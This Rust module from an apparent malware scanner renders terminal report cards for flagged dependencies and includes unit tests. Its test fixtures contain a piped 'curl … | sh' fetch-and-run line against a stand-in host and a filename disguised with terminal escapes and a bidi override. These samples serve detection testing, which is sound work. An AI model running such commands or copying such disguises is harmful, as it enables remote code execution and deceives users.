        let floor = verdict.map_or(Criticality::Suspicious, |v| row_floor(v.class, None));
        let traits = terminal_top_traits(&view, floor);
        let mut body = String::new();
        // A suspicious or hostile branch whose listed findings all fall short
        // of it names the member the model flagged, so the verdict points
        // somewhere a reader can look.
        let needed = match verdict.map(|v| v.class) {
            Some(Classification::Hostile) => Some(Criticality::Hostile),
            Some(Classification::Suspicious) => Some(Criticality::Suspicious),
            Some(Classification::Benign) | None => None,
        };
        if let Some(needed) = needed
            && !traits.iter().any(|t| t.criticality >= needed)
            && let Some(member) = subject.deciding_member()
        {
            let reason = format!("model flags {}", member_display_path(&member.path));
            push_reason(&mut body, &reason, rows_width);
        }
        if let Some(origin) = unusual_origin(rec) {
            push_reason(&mut body, &origin, rows_width);
        }
        let mut signals = Vec::new();
        if matches!(rec.outcome, fletch::fetch::Outcome::PinMismatch) {
            signals.push("checksum mismatch");
        }
        match subject.registry {
            Some(registry) => push_registry_rows(&mut body, registry, signals, false, rows_width),
            None if !signals.is_empty() => push_reason(&mut body, &signals.join(" · "), rows_width),
            None => {}
        }
        push_rows(&mut body, &traits, rows_width);
        branches.push(DependencyBranch {
            status: verdict.map_or(DependencyStatus::Ungraded, DependencyStatus::Graded),
            locator: display_locator(&rec.locator),
            location: declared_at(rec, index),
            body,
        });
    }

    for registry in registry_only(fetched) {
        // A registry-only entry (no bytes fetched, so no verdict) is shown only
        // when the registry itself flags it — a pulled version or a security
        // hold. "Older than fetch age limit" and other benign states are not
        // findings, and showing them would bury the ones that are.
        let record = &registry.provenance.record;
        let status = if record.security_hold == Some(true) {
            "ON HOLD"
        } else if record.version_removed == Some(true) {
            "REMOVED"
        } else {
            continue;
        };
        let view: Vec<&FileAnalysis> = report
            .files
            .iter()
            .filter(|file| file.id == registry.file_id)
            .collect();
        let mut body = String::new();
        push_registry_rows(&mut body, registry, Vec::new(), true, rows_width);
        push_rows(
            &mut body,
            &terminal_top_traits(&view, Criticality::Notable),
            rows_width,
        );
        branches.push(DependencyBranch {
            status: DependencyStatus::Registry(status),
            locator: display_locator(&registry.locator),
            location: String::new(),
            body,
        });
    }

    if branches.is_empty() {
        return None;
    }
    // Stable: fetch order holds among equals.
    branches.sort_by(|a, b| branch_order(a.status, b.status));
    let mut out = format!("\n{}\n", output::terminal_dependency_heading());
    let last = branches.len() - 1;
    for (i, branch) in branches.iter().enumerate() {
        out.push_str(&output::terminal_dependency_branch(
            branch.status,
            &branch.locator,
            &branch.location,
            &branch.body,
            i == last,
            width,
        ));
    }
    Some(out)
}

/// Graded branches worst first, then those the model could not grade, then
/// registry-only records.
fn branch_order(a: DependencyStatus, b: DependencyStatus) -> std::cmp::Ordering {
    use DependencyStatus::{Graded, Registry, Ungraded};
    use std::cmp::Ordering::{Equal, Greater, Less};
    match (a, b) {
        (Graded(a), Graded(b)) => worst_first(&a, &b),
        (Graded(_), _) | (Ungraded, Registry(_)) => Less,
        (_, Graded(_)) | (Registry(_), Ungraded) => Greater,
        (Ungraded, Ungraded) | (Registry(_), Registry(_)) => Equal,
    }
}

/// A dependency's locator as a reader needs it: a PURL without the qualifiers
/// that only pick which file of the release was fetched (`checksum`,
/// `file_name` — the bytes' own hash pins those), keeping any that could swap
/// the release itself (`repository_url`, `download_url`). Anything else — a
/// URL — as it was written.
fn display_locator(locator: &str) -> String {
    fletch::purl::Purl::parse(locator)
        .map_or_else(|_| locator.to_owned(), |purl| purl.identity().to_string())
}

/// A member of a fetched payload or archive, by its path inside it.
fn member_display_path(path: &str) -> String {
    decoded_region_display_path(path).unwrap_or_else(|| {
        terminal_safe_text(&collapse_decoded_dup(path).replace(ARCHIVE_DELIMITER, "/"))
    })
}

/// Where a dependency was declared, for its branch's location column: the
/// declaring file and, when a context window holds the reference, its line —
/// `Dockerfile:14`, or `line 14` in the scanned file itself.
fn declared_at(rec: &FetchRecord, index: &ReportIndex<'_>) -> String {
    let Some(file) = rec
        .source_sha256
        .as_deref()
        .and_then(|sha| index.by_sha.get(sha))
    else {
        return String::new();
    };
    let line = rec
        .source_offset
        .and_then(|offset| context_line_at(file, offset));
    if file.depth == 0 {
        return line.map_or_else(String::new, |line| format!("line {line}"));
    }
    let path = terminal_finding_path(&file.path);
    line.map_or_else(|| path.clone(), |line| format!("{path}:{line}"))
}

/// Where a dependency's bytes were served from, when that is news: a resolved
/// URL, or the end of its redirects, that is not a recognized download from
/// the locator's own registry. A PyPI package served by files.pythonhosted.org
/// tells the reader nothing; one served from anywhere else is the first thing
/// to check.
fn unusual_origin(rec: &FetchRecord) -> Option<String> {
    let typ = fletch::purl::Purl::parse(&rec.locator)
        .ok()
        .map(|purl| purl.typ().to_owned());
    let expected = |url: &str| {
        url == rec.locator
            || typ.as_deref().is_some_and(|typ| {
                fletch::purl::Purl::from_url(url).is_some_and(|purl| purl.typ() == typ)
            })
    };
    let resolved = rec.resolved_url.as_deref();
    let final_url = rec
        .final_url
        .as_deref()
        .filter(|url| Some(*url) != resolved);
    // The last hop served the bytes, so it is the one to name.
    [final_url, resolved]
        .into_iter()
        .flatten()
        .find(|url| !expected(url))
        .map(|url| format!("served from {}", output::tty_text(url)))
}

/// The registry's account of a dependency as at most two reason rows: its
/// standing (age, downloads, maintainers) and any warning signals on one,
/// a deprecation notice on the other. `flags_in_status` drops the removal and
/// security-hold signals a registry-only branch already names in its verdict
/// slot. The registry and metadata URLs behind the record stay in the JSON.
fn push_registry_rows(
    out: &mut String,
    registry: &DependencyRegistry,
    mut signals: Vec<&'static str>,
    flags_in_status: bool,
    width: usize,
) {
    let record = &registry.provenance.record;
    let mut parts = Vec::new();
    if let Some(age) = record.age_days {
        parts.push(format!("{age}d old"));
    }
    if let Some(downloads) = record.downloads_recent.or(record.downloads_total) {
        parts.push(format!("{} downloads", output::with_commas(downloads)));
    }
    if let Some(maintainers) = record.maintainers {
        let noun = if maintainers == 1 {
            "maintainer"
        } else {
            "maintainers"
        };
        parts.push(format!("{maintainers} {noun}"));
    }
    if !flags_in_status {
        if record.version_removed == Some(true) {
            signals.push("version removed");
        }
        if record.security_hold == Some(true) {
            signals.push("security hold");
        }
    }
    if record.publisher_in_maintainers == Some(false) {
        signals.push("publisher not in maintainers");
    }
    if record.publisher_verified == Some(false) {
        signals.push("publisher unverified");
    }
    if record.has_install_script == Some(true) {
        signals.push("install script");
    }
    parts.extend(signals.into_iter().map(str::to_owned));
    if !parts.is_empty() {
        push_reason(out, &parts.join(" \u{00b7} "), width);
    }
    if let Some(deprecated) = record.deprecated.as_deref() {
        // Publisher-written text: escaped so a notice cannot drive the terminal.
        push_reason(
            out,
            &format!("deprecated: {}", output::tty_text(deprecated)),
            width,
        );
    }
}

/// Append one reason row (` ·   text`) fitted to `width` columns.
fn push_reason(out: &mut String, text: &str, width: usize) {
    /// Leading space + marker rail + gutter.
    const PREFIX_WIDTH: usize = 5;
    let text = output::elide(text, width.saturating_sub(PREFIX_WIDTH), output::Keep::Head);
    let _ = writeln!(out, "{}", output::reason_line(&text));
}

/// Append a branch's finding rows, fitted to `width` columns.
fn push_rows(out: &mut String, traits: &[TerminalTrait], width: usize) {
    for row in output::terminal_trait_rows(traits, width).lines() {
        let _ = writeln!(out, "{row}");
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A name from a sample keeps its hostile characters visible, escaped:
    /// an OSC 8 hyperlink and a bidi override are evidence, never dropped and
    /// never acted on.
    #[test]
    fn hostile_characters_in_a_name_are_escaped_not_dropped() {
        let name = "\x1b]8;;https://evil.test\x07setup\u{202e}gpj.exe\x1b]8;;\x07";
        let shown = terminal_safe_text(name);
        assert!(!shown.contains('\x1b') && !shown.contains('\u{202e}'));
        assert!(shown.contains("\\u{1b}]8;;https://evil.test"), "{shown}");
        assert!(shown.contains("\\u{202e}"), "{shown}");
        assert_eq!(terminal_safe_text("a\n\tb  c"), "a b c");
    }

    fn terminal_report(value: serde_json::Value) -> cleave::AnalysisReport {
        serde_json::from_value(value).expect("valid terminal report fixture")
    }

    #[test]
    fn terminal_hostile_trait_stops_global_selection() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [
                {
                    "id": 0, "path": "sample.zip", "depth": 0,
                    "file_type": "zip", "sha256": "root", "size": 10,
                    "findings": [
                        {"id": "objectives/dropper::one", "desc": "Archive dropper", "conf": 0.99, "crit": "hostile"},
                        {"id": "objectives/member::copy", "desc": "Inherited copy", "conf": 1.0, "crit": "hostile", "src": 1}
                    ],
                    "composite_sources": {
                        "objectives/dropper::one": [{"file": 1, "line": 42}]
                    }
                },
                {
                    "id": 1, "path": "sample.zip!!nested/agent.py", "depth": 1,
                    "file_type": "python", "sha256": "member", "size": 8,
                    "findings": [
                        {"id": "objectives/member::copy", "desc": "Remote terminal agent", "conf": 0.98, "crit": "hostile"},
                        {"id": "micro-behaviors/evasion::one", "desc": "Hides execution", "conf": 0.9, "crit": "suspicious"},
                        {"id": "metadata/package::one", "desc": "Routine package metadata", "conf": 1.0, "crit": "notable"}
                    ]
                }
            ]
        }));

        let traits = terminal_top_traits(
            &report.files.iter().collect::<Vec<_>>(),
            Criticality::Notable,
        );
        assert_eq!(traits.len(), 1);
        assert_eq!(traits[0].description, "Archive dropper");
        assert_eq!(traits[0].location, "agent.py:42");
        assert!(traits.iter().all(|t| t.description != "Inherited copy"));
    }

    #[test]
    fn terminal_non_hostile_traits_still_fill_three_rows() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "sample.bin", "depth": 0,
                "file_type": "binary", "sha256": "root", "size": 10,
                "findings": [
                    {"id": "capabilities/network::one", "desc": "Contacts remote host", "conf": 0.99, "crit": "suspicious"},
                    {"id": "evasion/packing::one", "desc": "Packed executable", "conf": 0.98, "crit": "suspicious"},
                    {"id": "metadata/identity::one", "desc": "Unsigned identity", "conf": 0.97, "crit": "notable"},
                    {"id": "metadata/toolchain::one", "desc": "Compiler metadata", "conf": 0.96, "crit": "notable"},
                    {"id": "micro-behaviors/process/env::one", "desc": "Reads environment variables", "conf": 0.9, "crit": "notable",
                     "evidence": [{"method": "string", "source": "raw", "value": "getenv", "offsets": [64]}]}
                ]
            }]
        }));

        // The anchored notable fills the third row; the whole-file identity
        // facts, more confident but pointing at no place, do not.
        let traits = terminal_top_traits(
            &report.files.iter().collect::<Vec<_>>(),
            Criticality::Notable,
        );
        assert_eq!(traits.len(), 3);
        assert_eq!(traits[0].description, "Contacts remote host");
        assert_eq!(traits[1].description, "Packed executable");
        assert_eq!(traits[2].description, "Reads environment variables");

        // A benign card lists only the findings that disagree with it.
        let files: Vec<_> = report.files.iter().collect();
        let benign = terminal_top_traits(&files, row_floor(Classification::Benign, None));
        assert_eq!(benign.len(), 2);
        assert!(
            benign
                .iter()
                .all(|t| t.criticality >= Criticality::Suspicious)
        );
    }

    #[test]
    fn terminal_trait_location_omits_byte_offset() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [
                {
                    "id": 0, "path": "sample.zip", "depth": 0,
                    "file_type": "zip", "sha256": "root", "size": 10,
                    "findings": [
                        {"id": "evasion/packing::one", "desc": "Packed executable", "conf": 0.99, "crit": "suspicious"}
                    ],
                    "composite_sources": {
                        "evasion/packing::one": [{"file": 1, "offset": 1114110}]
                    }
                },
                {
                    "id": 1, "path": "sample.zip!!payload.exe", "depth": 1,
                    "file_type": "pe", "sha256": "member", "size": 8
                }
            ]
        }));

        let traits = terminal_top_traits(
            &report.files.iter().collect::<Vec<_>>(),
            Criticality::Notable,
        );
        assert_eq!(traits.len(), 1);
        assert_eq!(traits[0].location, "payload.exe");
        assert!(!traits[0].location.contains("@0x"));
    }

    #[test]
    fn terminal_identity_prefers_a_document_title() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "invoice.docx", "depth": 0,
                "file_type": "docx", "sha256": "root", "size": 10,
                "identity": {
                    "title": {"value": "Quarterly Results", "source": "office.title", "verified": false},
                    "producer": {"value": "Microsoft Word", "source": "office.app", "verified": false},
                    "trust": "unsigned"
                }
            }]
        }));
        assert_eq!(
            terminal_identity_summary(&report.files[0], "invoice.docx").as_deref(),
            Some("“Quarterly Results” · Microsoft Word")
        );
    }

    #[test]
    fn terminal_identity_hides_name_and_version_already_in_filename() {
        for (label, name, version) in [
            ("nordpass-1.0.2.tgz", "nordpass", "1.0.2"),
            (
                "/tmp/atomscan-2.5.0-aarch64-apple-darwin.tar.gz",
                "atomscan",
                "2.5.0-aarch64-apple-darwin",
            ),
        ] {
            let report = terminal_report(serde_json::json!({
                "version": "3",
                "files": [{
                    "id": 0, "path": label, "depth": 0,
                    "file_type": "archive", "sha256": "root", "size": 10,
                    "identity": {
                        "name": {"value": name, "source": "package.name", "verified": false},
                        "version": {"value": version, "source": "package.version", "verified": false},
                        "trust": "unsigned"
                    }
                }]
            }));
            assert_eq!(terminal_identity_summary(&report.files[0], label), None);
        }
    }

    #[test]
    fn terminal_identity_keeps_additional_producer_information() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "agent-1.2.3.tgz", "depth": 0,
                "file_type": "npm", "sha256": "root", "size": 10,
                "identity": {
                    "name": {"value": "agent", "source": "package.name", "verified": false},
                    "version": {"value": "1.2.3", "source": "package.version", "verified": false},
                    "producer": {"value": "Example Labs", "source": "package.author", "verified": false},
                    "trust": "unsigned"
                }
            }]
        }));
        assert_eq!(
            terminal_identity_summary(&report.files[0], "agent-1.2.3.tgz").as_deref(),
            Some("agent 1.2.3 · Example Labs")
        );
    }

    #[test]
    fn collapse_decoded_dup_drops_the_repeated_member() {
        // A decoded region: the member repeats around the archive delimiter.
        assert_eq!(
            collapse_decoded_dup("root!!pkg.tar!!a/b/server.js!!a/b/server.js##unicode-escape@224"),
            "root!!pkg.tar!!a/b/server.js##unicode-escape@224"
        );
        // No `##` marker, or no doubling: returned unchanged.
        assert_eq!(
            collapse_decoded_dup("root!!pkg!!a/b.js"),
            "root!!pkg!!a/b.js"
        );
        assert_eq!(
            collapse_decoded_dup("root!!pkg!!a/b.js##base64@0"),
            "root!!pkg!!a/b.js##base64@0"
        );
        // A decoder may repeat the root itself around the delimiter.
        assert_eq!(
            collapse_decoded_dup("root.sh!!root.sh##base64@1"),
            "root.sh##base64@1"
        );
    }

    #[test]
    fn decoded_regions_use_relationship_labels() {
        assert_eq!(
            decoded_region_display_path("/tmp/sample.sh##base64@11096").as_deref(),
            Some("embedded base64 @ 11096")
        );
        assert_eq!(
            decoded_region_display_path("root.zip!!scripts/install.js##unicode-escape@20")
                .as_deref(),
            Some("install.js \u{00b7} embedded unicode escape @ 20")
        );
        assert_eq!(
            package_display_path("/tmp/sample.sh##base64@21"),
            "embedded base64 @ 21"
        );
    }

    fn empty_report() -> cleave::AnalysisReport {
        serde_json::from_value(serde_json::json!({"version": "3"})).unwrap()
    }

    fn fetch_record(locator: &str, resolved: &str) -> FetchRecord {
        serde_json::from_value(serde_json::json!({
            "source_sha256": "r".repeat(64),
            "source_offset": 42,
            "kind": "url_fetch",
            "locator": locator,
            "resolved_url": resolved,
            "content_sha256": "a".repeat(64),
            "fetched_at": 1,
            "served": "network",
            "outcome": "ok",
        }))
        .unwrap()
    }

    /// A URL is named only when it is news: never when it repeats the
    /// locator or is the locator's own registry serving it, always when the
    /// bytes came from somewhere else.
    #[test]
    fn terminal_origin_names_only_an_unexpected_source() {
        let mut rec = fetch_record(
            "https://example.test/stage.sh",
            "https://example.test/stage.sh",
        );
        rec.final_url = Some("https://example.test/stage.sh".to_string());
        assert_eq!(unusual_origin(&rec), None);
        rec.final_url = Some("https://cdn.example.test/stage.sh".to_string());
        assert_eq!(
            unusual_origin(&rec).as_deref(),
            Some("served from https://cdn.example.test/stage.sh")
        );

        let pypi = "https://files.pythonhosted.org/packages/d8/94/e6c3/ty-0.0.112.tar.gz";
        let rec = fetch_record("pkg:pypi/ty@0.0.112?file_name=ty-0.0.112.tar.gz", pypi);
        assert_eq!(unusual_origin(&rec), None);
        let rec = fetch_record(
            "pkg:pypi/ty@0.0.112",
            "https://mirror.example/ty-0.0.112.tar.gz",
        );
        assert_eq!(
            unusual_origin(&rec).as_deref(),
            Some("served from https://mirror.example/ty-0.0.112.tar.gz")
        );
        // A registry's download for another ecosystem is not this one's.
        let rec = fetch_record("pkg:npm/ty@0.0.112", pypi);
        assert!(unusual_origin(&rec).is_some());
    }

    /// The qualifiers that only pick a file of the release go; the ones that
    /// could swap the release itself stay; a URL is left as written.
    #[test]
    fn terminal_locator_keeps_only_release_changing_qualifiers() {
        assert_eq!(
            display_locator(
                "pkg:pypi/ty@0.0.112?checksum=sha256:8e7e,md5:7503&file_name=ty-0.0.112.tar.gz"
            ),
            "pkg:pypi/ty@0.0.112"
        );
        assert!(
            display_locator("pkg:pypi/ty@0.0.112?repository_url=https://mirror.example/simple")
                .contains("repository_url=")
        );
        assert_eq!(
            display_locator("https://example.test/stage.sh"),
            "https://example.test/stage.sh"
        );
    }

    /// Where a dependency was declared: the line in the scanned file itself,
    /// or the declaring member with its line — and only the name when no
    /// context window holds the reference.
    #[test]
    fn terminal_dependency_location_names_the_declaring_line() {
        let mut report = empty_report();
        let mut root = cleave::FileAnalysis {
            id: 0,
            path: "dropper.sh".to_string(),
            sha256: "r".repeat(64),
            context: vec![cleave::types::ContextLine {
                loc: 30,
                line: Some(3),
                col: None,
                data: b"\n\ncurl -s https://example.test/stage.sh | sh\n".to_vec(),
            }],
            ..cleave::FileAnalysis::default()
        };
        report.files = vec![root.clone()];
        let rec = fetch_record(
            "https://example.test/stage.sh",
            "https://example.test/stage.sh",
        );
        // Offset 42 is 12 bytes into the window, past two newlines.
        assert_eq!(declared_at(&rec, &ReportIndex::new(&report)), "line 5");
        root.depth = 1;
        root.path = "pkg.tgz!!scripts/install.sh".to_string();
        report.files = vec![root.clone()];
        assert_eq!(
            declared_at(&rec, &ReportIndex::new(&report)),
            "install.sh:5"
        );
        root.context.clear();
        report.files = vec![root];
        assert_eq!(declared_at(&rec, &ReportIndex::new(&report)), "install.sh");
    }

    /// A notable finding that describes the file as a whole — no span, no
    /// positioned leg — stays off the card; one at a place in the code, and
    /// every suspicious one, shows.
    #[test]
    fn terminal_notable_whole_file_facts_stay_off_the_card() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "pkg.tgz", "depth": 0,
                "file_type": "npm", "sha256": "root", "size": 10,
                "findings": [
                    {"id": "metadata/archive/layout/file-many-members::at-least-120", "desc": "Archive contains at least 120 members", "conf": 1.0, "crit": "notable"},
                    {"id": "metadata/file/entropy/near-maximum::whole-file", "desc": "Whole-file entropy at least 7.98 bits", "conf": 1.0, "crit": "notable"},
                    {"id": "micro-behaviors/fs/site-packages::ref", "desc": "References the site-packages directory", "conf": 0.9, "crit": "notable",
                     "evidence": [{"method": "string", "source": "raw", "value": "site-packages", "offsets": [12]}]},
                    {"id": "objectives/evasion/packed::whole", "desc": "Packed executable", "conf": 0.9, "crit": "suspicious"}
                ]
            }]
        }));
        let traits = terminal_top_traits(
            &report.files.iter().collect::<Vec<_>>(),
            Criticality::Notable,
        );
        let shown: Vec<&str> = traits.iter().map(|t| t.description.as_str()).collect();
        assert_eq!(
            shown,
            [
                "Packed executable",
                "References the site-packages directory"
            ]
        );
    }

    /// The whole local card for each way a review settles a file: the mark in
    /// place of a confidence, the banner note only where the rules contest a
    /// clearance, and hint rows only where the card is not a cleared one.
    #[test]
    fn a_reviewed_card_carries_its_mark_and_the_rows_that_bear_on_it() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "tool.py", "depth": 0,
                "file_type": "python", "sha256": "root", "size": 10,
                "findings": [
                    {"id": "objectives/c2/shell::reverse", "desc": "Builds a reverse shell", "conf": 0.9, "crit": "hostile"},
                    {"id": "objectives/exfil/creds::post", "desc": "Posts stored credentials", "conf": 0.9, "crit": "hostile"},
                    {"id": "micro-behaviors/net/http::get", "desc": "Calls an HTTP GET", "conf": 0.9, "crit": "notable",
                     "evidence": [{"method": "string", "source": "raw", "value": "requests.get", "offsets": [12]}]}
                ]
            }]
        }));
        let hints = terminal_report(serde_json::json!({
            "version": "3",
            "files": [{
                "id": 0, "path": "tool.py", "depth": 0,
                "file_type": "python", "sha256": "root", "size": 10,
                "findings": [
                    {"id": "micro-behaviors/net/http::get", "desc": "Calls an HTTP GET", "conf": 0.9, "crit": "notable",
                     "evidence": [{"method": "string", "source": "raw", "value": "requests.get", "offsets": [12]}]}
                ]
            }]
        }));
        let card = |report: &cleave::AnalysisReport, class, review, note: Option<&str>| {
            let decision = Decision {
                class,
                probability: 0.9,
                threshold: 0.5,
                level: Level::At(0),
            };
            let head = CardHead {
                decision: &decision,
                own: class,
                raised_by: note.map(str::to_owned),
                review: Some(review),
                reasons: &[],
                interpretation: None,
                uplink_reason: Some("Remote administration tool"),
                sha256: "root",
                label: "tool.py",
                bloom_mark: None,
                provenance: CardProvenance::default(),
            };
            let files: Vec<&FileAnalysis> = report.files.iter().collect();
            output::strip_ansi(&render_terminal_context(&files, &head, &MemberEvals::new()))
        };

        // Cleared, and two hostile rules contest it: held at suspicious.
        let contested = card(
            &report,
            Classification::Suspicious,
            ReviewLabel::Good,
            Some("cleared by review"),
        );
        assert!(contested.contains("SUSPECT"), "{contested}");
        assert!(contested.contains("cleared by review"), "{contested}");
        assert!(!contested.contains('%'), "{contested}");
        assert!(
            contested.contains("Remote administration tool"),
            "{contested}"
        );
        assert!(contested.contains("Builds a reverse shell"), "{contested}");
        assert!(
            contested.contains("Posts stored credentials"),
            "{contested}"
        );
        assert!(!contested.contains("Calls an HTTP GET"), "{contested}");

        // Cleared with nothing severe: no rows at all.
        let cleared = card(&hints, Classification::Benign, ReviewLabel::Good, None);
        assert!(cleared.contains("BENIGN"), "{cleared}");
        assert!(!cleared.contains("Calls an HTTP GET"), "{cleared}");

        // Convicted or dual-use with only hints to show: the hints show.
        let convicted = card(&hints, Classification::Hostile, ReviewLabel::Bad, None);
        assert!(convicted.contains("HOSTILE"), "{convicted}");
        assert!(convicted.contains("Calls an HTTP GET"), "{convicted}");
        let dual_use = card(
            &hints,
            Classification::Suspicious,
            ReviewLabel::DualUse,
            None,
        );
        assert!(dual_use.contains("DUAL-USE"), "{dual_use}");
        assert!(dual_use.contains("Calls an HTTP GET"), "{dual_use}");
    }
}
